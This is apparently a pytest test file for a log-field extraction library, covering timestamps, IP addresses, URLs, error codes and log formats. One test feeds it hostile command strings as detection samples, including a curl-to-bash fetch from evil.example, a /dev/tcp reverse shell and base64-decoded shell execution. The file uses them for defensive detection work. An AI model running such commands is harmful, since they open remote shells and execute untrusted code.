import json

from logscope.extractors import SourceProfile, build_source_profile, extract_fields, write_default_config

def test_extracts_common_indicators():
    timestamp, level, fields = extract_fields(
        "2026-12-01T08:30:00Z WARNING login from 192.0.2.10 https://example.com/a admin@example.com"
    )
    assert timestamp == "2026-12-01T08:30:00Z"
    assert level == "WARNING"
    assert "192.0.2.10" in fields["ip_addresses"]
    assert "https://example.com/a" in fields["urls"]
    assert "admin@example.com" in fields["emails"]

def test_ipv4_validation_and_ports():
    _, _, fields = extract_fields(
        "bad 999.999.999.999 and 256.1.1.1 good 10.0.0.1:8080 badport 10.0.0.2:99999"
    )
    assert fields["ip_addresses"] == ["10.0.0.1", "10.0.0.2"]
    assert fields["ipv4_addresses"] == ["10.0.0.1", "10.0.0.2"]
    assert fields["ipv6_addresses"] == []
    assert fields["ip_ports"] == ["10.0.0.1:8080"]

def test_ipv6_addresses_and_ports():
    _, _, fields = extract_fields(
        "peers ::1 2001:db8::1 fe80::1%eth0 ::ffff:192.0.2.99 [2001:db8::2]:443"
    )
    for addr in ["::1", "2001:db8::1", "fe80::1%eth0", "::ffff:192.0.2.99", "2001:db8::2"]:
        assert addr in fields["ipv6_addresses"], addr
        assert addr in fields["ip_addresses"], addr
    assert "[2001:db8::2]:443" in fields["ip_ports"]

def test_mac_and_time_are_not_ipv6():
    _, _, fields = extract_fields("at 08:30:00 from AA:BB:CC:DD:EE:FF")
    assert fields["mac_addresses"] == ["AA:BB:CC:DD:EE:FF"]
    assert fields["ipv6_addresses"] == []

def test_timestamp_formats():
    cases = [
        ("2026-12-01T08:30:00.123+08:00 INFO x", "2026-12-01T08:30:00.123+08:00"),
        ("Dec  1 08:30:00 host sshd: failed", "Dec  1 08:30:00"),
        ('01/Dec/2026:08:30:00 +0800 "GET / HTTP/1.1" 200', "01/Dec/2026:08:30:00 +0800"),
        ("12/01/2026 08:30:00 INFO x", "12/01/2026 08:30:00"),
        ("08:30:00.123 INFO x", "08:30:00.123"),
        ("ts=1735689600 INFO x", "1735689600"),
        ("ts=1735689600000 INFO x", "1735689600000"),
        ("2026-12-01 INFO x", "2026-12-01"),
    ]
    for line, expected in cases:
        timestamp, _, fields = extract_fields(line)
        assert timestamp == expected, line
        assert expected in fields["timestamps"], line

def test_url_trimming_and_params():
    _, _, fields = extract_fields(
        "(see https://example.com/path_(foo)), and https://a.example/x?a=1&b=2; "
        "plus ftp://files.example/pub/file.txt?empty="
    )
    assert "https://example.com/path_(foo)" in fields["urls"]
    assert "https://a.example/x?a=1&b=2" in fields["urls"]
    assert "ftp://files.example/pub/file.txt?empty=" in fields["urls"]
    assert fields["url_params"] == ["a=1", "b=2", "empty="]
    assert fields["url_param_keys"] == ["a", "b", "empty"]

def test_http_status_codes():
    _, _, fields = extract_fields(
        'HTTP/1.1 404 Not Found status=500 code: 403 resp 503 "GET /x HTTP/1.1" 200 12'
    )
    assert fields["http_status_codes"] == ["404", "500", "403", "503", "200"]
    _, _, plain = extract_fields("sshd[123]: processed 200 items, count=42")
    assert plain["http_status_codes"] == []

def test_error_codes():
    _, _, fields = extract_fields(
        "failed errno=EACCES error_code=0xC0000005 ERR_TIMEOUT E1001 exit code 127"
    )
    for code in ["EACCES", "0xC0000005", "ERR_TIMEOUT", "E1001", "127"]:
        assert code in fields["error_codes"], code

def test_rce_indicators():
    cases = [
        ("curl -s http://evil.example/x.sh | bash", "pipe_to_shell"),
        ("GET /?cmd=$(id) HTTP/1.1", "command_substitution"),
        ("powershell.exe -EncodedCommand dABlAHgAZQ==", "powershell_exec"),
        ("bash -i >& /dev/tcp/10.0.0.2/4444 0>&1", "reverse_shell"),
        ('python3 -c "import os"', "interpreter_exec"),
        ("running eval(user_input)", "eval_exec"),
        ("echo aGVsbG8= | base64 -d | sh", "decode_exec"),
        ("setup; curl http://evil.example/x", "shell_chain"),
    ]
    for line, label in cases:
        _, _, fields = extract_fields(line)
        assert label in fields["rce_indicators"], line

def test_rce_indicators_absent_on_normal_line():
    _, _, fields = extract_fields("normal INFO all good, user bob logged in; session id=42")
    assert fields["rce_indicators"] == []

def test_common_identifiers():
    _, _, fields = extract_fields(
        "GET /a CVE-2024-12345 uuid 550e8400-e29b-41d4-a716-446655440000 mac AA:BB:CC:DD:EE:FF"
    )
    assert fields["http_methods"] == ["GET"]
    assert fields["cve_ids"] == ["CVE-2024-12345"]
    assert fields["uuids"] == ["550e8400-e29b-41d4-a716-446655440000"]
    assert fields["mac_addresses"] == ["AA:BB:CC:DD:EE:FF"]

def test_level_aliases():
    _, level, _ = extract_fields("FATAL database down")
    assert level == "CRITICAL"
    _, level, _ = extract_fields("SEVERE database down")
    assert level == "ERROR"


def test_invalid_timestamps_rejected():
    for line in ["2026-99-99T99:99:99Z INFO bad", "at 99:99:99 something", "2026-02-30T08:00:00Z INFO bad"]:
        timestamp, _, fields = extract_fields(line)
        assert timestamp is None, line
        assert fields["timestamps"] == [], line

def test_json_structured_status_and_level():
    timestamp, level, fields = extract_fields(
        '{"ts":"2026-12-01T08:30:00Z","level":"error","src_ip":"10.1.2.3","status":500,"msg":"failed https://ex.com/a?x=1"}'
    )
    assert timestamp == "2026-12-01T08:30:00Z"
    assert level == "ERROR"
    assert fields["http_status_codes"] == ["500"]
    assert "10.1.2.3" in fields["ip_addresses"]
    assert fields["url_params"] == ["x=1"]

def test_json_epoch_and_numeric_severity():
    timestamp, level, fields = extract_fields(
        '{"timestamp":1735689600,"severity":3,"code":"0xC0000005"}'
    )
    assert timestamp == "1735689600"
    assert level == "ERROR"
    assert "0xC0000005" in fields["error_codes"]

def test_logfmt_labelled_fields():
    _, level, fields = extract_fields(
        'ts=2026-12-01T08:30:00Z level=err src_ip=10.1.2.3 status=503 path="/search?q=test&page=2" ua="Mozilla/5.0 (X11)"'
    )
    assert level == "ERROR"
    assert fields["http_status_codes"] == ["503"]
    assert fields["request_paths"] == ["/search?q=test&page=2"]
    assert fields["url_params"] == ["q=test", "page=2"]
    assert fields["user_agents"] == ["Mozilla/5.0 (X11)"]

def test_access_log_path_params_and_user_agent():
    _, _, fields = extract_fields(
        '192.168.1.1 - frank [01/Dec/2026:08:30:00 +0800] "GET /search?q=test HTTP/1.1" 200 2326 '
        '"https://ref.example/home?r=1" "Mozilla/5.0 (Windows NT 10.0)"'
    )
    assert fields["request_paths"] == ["/search?q=test"]
    assert "q=test" in fields["url_params"]
    assert "r=1" in fields["url_params"]
    assert fields["user_agents"] == ["Mozilla/5.0 (Windows NT 10.0)"]
    assert fields["http_status_codes"] == ["200"]
    assert fields["http_methods"] == ["GET"]

def test_ipv6_url_and_invalid_urls():
    _, _, fields = extract_fields("hit http://[2001:db8::1]:8080/a?x=1&y=2 done")
    assert fields["urls"] == ["http://[2001:db8::1]:8080/a?x=1&y=2"]
    assert fields["url_params"] == ["x=1", "y=2"]
    _, _, bad = extract_fields("hit http://example.com:99999/a and http://999.999.1.1/b and http://ok.example/b")
    assert bad["urls"] == ["http://ok.example/b"]

def test_rfc2822_timestamp():
    timestamp, _, fields = extract_fields("Mon, 01 Dec 2026 08:30:00 GMT INFO mail")
    assert timestamp == "Mon, 01 Dec 2026 08:30:00 GMT"
    assert fields["timestamps"] == ["Mon, 01 Dec 2026 08:30:00 GMT"]

def test_syslog_pri_level():
    timestamp, level, _ = extract_fields("<134>Dec  1 08:30:00 host app: hello")
    assert timestamp == "Dec  1 08:30:00"
    assert level == "INFO"

def test_filenames_are_not_domains():
    _, _, fields = extract_fields("opened app.py and run.sh then visited example.com")
    assert fields["domains"] == ["example.com"]

def test_cidr_ranges():
    _, _, fields = extract_fields("subnet 10.0.0.0/24 and 2001:db8::/32 blocked")
    assert fields["cidrs"] == ["10.0.0.0/24", "2001:db8::/32"]

def test_errno_space_form():
    _, _, fields = extract_fields("connect failed errno 111 Connection refused")
    assert fields["error_codes"] == ["111"]


def test_template_hints_learn_unknown_format():
    lines = [
        "2026.12.01 event NOTICE peer=10.0.0.1 session opened",
        "2026.12.01 event NOTICE peer=10.0.0.2 session opened",
        "2026.12.01 event NOTICE peer=10.0.0.3 session closed",
        "2026.12.01 event NOTICE peer=10.0.0.4 session opened",
    ]
    profile = build_source_profile(lines)
    all_hints = [hint for group in profile.position_hints.values() for hint in group.values()]
    assert "timestamps" in all_hints
    assert "ipv4_addresses" in all_hints
    _, _, without = extract_fields(lines[0])
    assert without["timestamps"] == []
    timestamp, _, fields = extract_fields(lines[0], profile=profile)
    assert timestamp == "2026.12.01"
    assert "10.0.0.1" in fields["ip_addresses"]

def test_cef_and_rfc5424():
    timestamp, level, fields = extract_fields(
        "<165>1 2026-12-01T08:30:00Z host app 1234 MSGID - failure from 10.0.0.9"
    )
    assert timestamp == "2026-12-01T08:30:00Z"
    assert level == "NOTICE"
    assert "10.0.0.9" in fields["ip_addresses"]

    _, level, fields = extract_fields(
        "CEF:0|Vendor|Product|1.0|100|port-scan|7|src=10.9.9.9 spt=1234 msg=scan"
    )
    assert level == "ERROR"
    assert "10.9.9.9" in fields["ip_addresses"]

def test_field_meta_provenance():
    meta = {}
    extract_fields('{"level":"error","status":500,"msg":"x 10.0.0.1"}', meta=meta)
    assert meta["http_status_codes"] == "structured"
    assert meta["ip_addresses"] == "validated"
    assert meta["level"] == "structured"

    plain_meta = {}
    extract_fields("plain INFO hi from 10.0.0.1", meta=plain_meta)
    assert plain_meta["ip_addresses"] == "validated"
    assert plain_meta["level"] == "regex"

def test_profile_suppressions_and_extra_patterns():
    profile = SourceProfile(
        suppressions={"domains": {"example.com"}},
        extra_patterns={"phones": [r"\+?\d[\d\-]{7,}\d"]},
    )
    _, _, fields = extract_fields(
        "visited example.com other.org call +1-555-123-4567", profile=profile
    )
    assert fields["domains"] == ["other.org"]
    assert fields["phones"] == ["+1-555-123-4567"]

def test_date_order_voting():
    profile = build_source_profile([
        "13/01/2026 10:00:00 INFO a",
        "02/01/2026 10:00:00 INFO b",
        "25/12/2026 10:00:00 INFO c",
    ])
    assert profile.date_order == "DMY"


def test_write_default_config(tmp_path):
    import pytest

    target = tmp_path / "logscope.json"
    write_default_config(target)
    data = json.loads(target.read_text())
    assert data["date_order"] is None
    assert data["reference_year"] is None
    assert data["suppressions"] == {}
    assert data["extra_patterns"] == {}
    with pytest.raises(FileExistsError):
        write_default_config(target)
    target.write_text("{}")
    write_default_config(target, force=True)
    assert json.loads(target.read_text())["date_order"] is None
